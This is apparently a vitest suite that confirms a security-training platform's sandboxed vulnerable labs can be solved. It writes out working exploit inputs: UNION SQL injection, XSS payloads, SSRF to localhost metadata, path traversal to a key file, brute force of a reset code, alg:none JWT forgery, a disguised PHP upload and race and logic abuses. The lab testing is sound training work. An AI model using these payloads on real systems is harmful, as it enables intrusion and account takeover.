// Internal QA: confirms each lab challenge is solvable (flags reachable) so students are never stuck on a broken lab.
import { afterAll, describe, expect, it } from 'vitest';
import { spawn, type ChildProcess } from 'node:child_process';
import path from 'node:path';
import net from 'node:net';

const procs: ChildProcess[] = [];
afterAll(() => procs.forEach((p) => p.kill()));

async function freePort() {
  return new Promise<number>((r) => {
    const s = net.createServer().listen(0, '127.0.0.1', () => {
      const p = (s.address() as net.AddressInfo).port;
      s.close(() => r(p));
    });
  });
}

async function startLab(app: string, slugs: string[]) {
  const port = await freePort();
  const flags = Object.fromEntries(slugs.map((s) => [s, `CA{test_${s.replace(/-/g, '_')}}`]));
  const p = spawn(process.execPath, [path.resolve(__dirname, '../../labs/server.js')], {
    env: { PATH: process.env.PATH, PORT: String(port), HOST: '127.0.0.1', LAB_APP: app, LAB_FLAGS: JSON.stringify(flags), BASE_PATH: '/s/x', CYBERARENA_LAB_SANDBOX: '1' },
    stdio: 'ignore',
  });
  procs.push(p);
  const base = `http://127.0.0.1:${port}/s/x`;
  for (let i = 0; i < 60; i++) {
    try {
      await fetch(`http://127.0.0.1:${port}/healthz`);
      break;
    } catch {
      await new Promise((r) => setTimeout(r, 100));
    }
  }
  return { base, flags };
}
const form = (o: Record<string, string>) => ({ method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams(o).toString(), redirect: 'manual' as const });
const json = (o: unknown, h: Record<string, string> = {}) => ({ method: 'POST', headers: { 'content-type': 'application/json', ...h }, body: JSON.stringify(o) });

describe('lab solvability', () => {
  it('refuses to start outside the sandbox', async () => {
    const p = spawn(process.execPath, [path.resolve(__dirname, '../../labs/server.js')], { env: { PATH: process.env.PATH, LAB_APP: 'vulnshop' } });
    const code = await new Promise((r) => p.on('exit', r));
    expect(code).toBe(1);
  });

  it('vulnshop', async () => {
    const { base, flags } = await startLab('vulnshop', ['shop-xss', 'shop-idor', 'shop-sqli', 'shop-logic']);
    expect(await (await fetch(`${base}/orders/1001`)).text()).toContain(flags['shop-idor']);
    const q = encodeURIComponent("zz' UNION SELECT id,label,secret,'x' FROM staff_vault--");
    expect(await (await fetch(`${base}/?q=${q}`)).text()).toContain(flags['shop-sqli']);
    const co = await (await fetch(`${base}/api/checkout`, json({ items: [{ id: 99, price: 1, qty: 1 }] }))).json();
    expect(co.message).toContain(flags['shop-logic']);
    await fetch(`${base}/product/1/review`, form({ text: '<img src=x onerror=alert(1)>' }));
    expect(await (await fetch(`${base}/product/1`)).text()).toContain(flags['shop-xss']);
  });

  it('vulnapi', async () => {
    const { base, flags } = await startLab('vulnapi', ['api-exposure', 'api-bola', 'api-mass', 'api-ssrf']);
    expect(await (await fetch(`${base}/api/v1/debug/config`)).text()).toContain(flags['api-exposure']);
    const { token } = await (await fetch(`${base}/api/v1/login`, json({ username: 'student', password: 'student' }))).json();
    const h = { authorization: `Bearer ${token}` };
    expect(await (await fetch(`${base}/api/v1/users/1`, { headers: h })).text()).toContain(flags['api-bola']);
    expect((await fetch(`${base}/api/v1/admin/vault`, { headers: h })).status).toBe(403);
    expect((await fetch(`${base}/internal/metadata`)).status).toBe(403);
    const blocked = await fetch(`${base}/api/v1/avatar/import`, json({ url: 'http://localhost:8080/internal/metadata' }, h));
    expect(blocked.status).toBe(400);
    const external = await fetch(`${base}/api/v1/avatar/import`, json({ url: 'http://example.com/' }, h));
    expect(external.status).toBe(502);
    expect(await (await fetch(`${base}/api/v1/avatar/import`, json({ url: 'http://127.0.0.1:8080/internal/metadata' }, h))).text()).toContain(flags['api-ssrf']);
    await fetch(`${base}/api/v1/me`, { method: 'PATCH', headers: { ...h, 'content-type': 'application/json' }, body: JSON.stringify({ role: 'admin' }) });
    expect(await (await fetch(`${base}/api/v1/admin/vault`, { headers: h })).text()).toContain(flags['api-mass']);
  });

  it('vulnblog', async () => {
    const { base, flags } = await startLab('vulnblog', ['blog-misconfig', 'blog-xss', 'blog-bac', 'blog-traversal']);
    expect(await (await fetch(`${base}/robots.txt`)).text()).toContain('/backup/');
    expect(await (await fetch(`${base}/backup/config.php.bak`)).text()).toContain(flags['blog-misconfig']);
    expect((await fetch(`${base}/admin`)).status).toBe(403);
    expect(await (await fetch(`${base}/admin`, { headers: { cookie: 'blog_role=admin' } })).text()).toContain(flags['blog-bac']);
    expect(await (await fetch(`${base}/theme?file=../config/settings.ini`)).text()).toContain(flags['blog-traversal']);
    await fetch(`${base}/post/1/comment`, form({ by: 'x', text: '<script>alert(1)</script>' }));
    expect(await (await fetch(`${base}/post/1`)).text()).toContain(flags['blog-xss']);
  });

  it('vulnauth', async () => {
    const { base, flags } = await startLab('vulnauth', ['auth-enum', 'auth-reset', 'auth-token']);
    const loginAs = async (u: string, p: string) => {
      const r = await fetch(`${base}/login`, form({ username: u, password: p }));
      return { loc: r.headers.get('location') ?? '', cookie: (r.headers.get('set-cookie') ?? '').split(';')[0] };
    };
    expect((await loginAs('ghost', 'x')).loc).toContain('akkaunt');
    expect((await loginAs('mlopez', 'x')).loc).toContain(encodeURIComponent("Parol noto'g'ri"));
    const staff = await loginAs('mlopez', 'Summer2024!');
    expect(await (await fetch(`${base}/dashboard`, { headers: { cookie: staff.cookie } })).text()).toContain(flags['auth-enum']);

    await fetch(`${base}/reset/request`, form({ username: 'admin' }));
    let reset = false;
    for (let i = 0; i < 1000 && !reset; i++) {
      const r = await fetch(`${base}/reset/confirm`, form({ username: 'admin', code: String(i).padStart(3, '0'), password: 'pwned123' }));
      reset = (r.headers.get('location') ?? '').includes(encodeURIComponent("Parol o'zgartirildi"));
    }
    expect(reset).toBe(true);
    const adm = await loginAs('admin', 'pwned123');
    expect(await (await fetch(`${base}/dashboard`, { headers: { cookie: adm.cookie } })).text()).toContain(flags['auth-reset']);

    const b64 = (o: unknown) => Buffer.from(JSON.stringify(o)).toString('base64url');
    const forged = `${b64({ alg: 'none', typ: 'JWT' })}.${b64({ sub: 'student', role: 'vip' })}.`;
    expect(await (await fetch(`${base}/api/vip`, { headers: { authorization: `Bearer ${forged}` } })).text()).toContain(flags['auth-token']);
    const tampered = `${b64({ alg: 'HS256', typ: 'JWT' })}.${b64({ sub: 'student', role: 'vip' })}.abc`;
    expect((await fetch(`${base}/api/vip`, { headers: { authorization: `Bearer ${tampered}` } })).status).toBe(401);
  }, 60000);

  it('vulnfiles', async () => {
    const { base, flags } = await startLab('vulnfiles', ['files-exposure', 'files-traversal', 'files-upload']);
    expect(await (await fetch(`${base}/shared/`)).text()).toContain('.hr-salaries-2026.csv');
    expect(await (await fetch(`${base}/shared/.hr-salaries-2026.csv`)).text()).toContain(flags['files-exposure']);
    expect((await fetch(`${base}/download?name=../../secret/server.key`)).status).toBe(404);
    expect(await (await fetch(`${base}/download?name=../../../secret/server.key`)).text()).toContain(flags['files-traversal']);
    expect((await fetch(`${base}/api/upload`, json({ filename: 'a.php', contentType: 'text/plain', data: '' }))).status).toBe(400);
    const up = await (await fetch(`${base}/api/upload`, json({ filename: 'a.php', contentType: 'image/png', data: 'PD9waHA=' }))).json();
    expect(await (await fetch(`http://${new URL(base).host}${up.url}`)).text()).toContain(flags['files-upload']);
  });

  it('vulnbank', async () => {
    const { base, flags } = await startLab('vulnbank', ['bank-logic', 'bank-race']);
    await Promise.all([1, 2, 3].map(() => fetch(`${base}/vouchers/redeem`, form({ code: 'WELCOME50' }))));
    expect(await (await fetch(`${base}/`)).text()).toContain(flags['bank-race']);
    await fetch(`${base}/transfer`, form({ to: 'alice', amount: '-20000' }));
    expect(await (await fetch(`${base}/`)).text()).toContain(flags['bank-logic']);
  });
});
